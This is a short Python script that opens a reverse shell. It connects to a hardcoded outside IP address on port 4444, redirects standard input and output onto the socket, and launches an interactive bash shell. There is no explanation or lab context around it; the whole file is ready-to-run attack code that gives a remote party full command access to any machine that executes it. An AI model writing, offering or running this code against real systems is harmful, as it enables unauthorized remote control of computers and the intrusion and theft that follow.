#!/usr/bin/env python3
import socket
import subprocess
import os

# Target host and port
HOST = '23.88.55.178'
PORT = 4444

def reverse_shell():
    try:
        # Create socket connection
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((HOST, PORT))
        
        # Redirect stdin, stdout, stderr to the socket
        os.dup2(s.fileno(), 0)  # stdin
        os.dup2(s.fileno(), 1)  # stdout
        os.dup2(s.fileno(), 2)  # stderr
        
        # Spawn bash shell
        subprocess.call(['/bin/bash', '-i'])
        
    except Exception as e:
        print(f"Error: {e}")
    finally:
        s.close()

if __name__ == '__main__':
    reverse_shell()

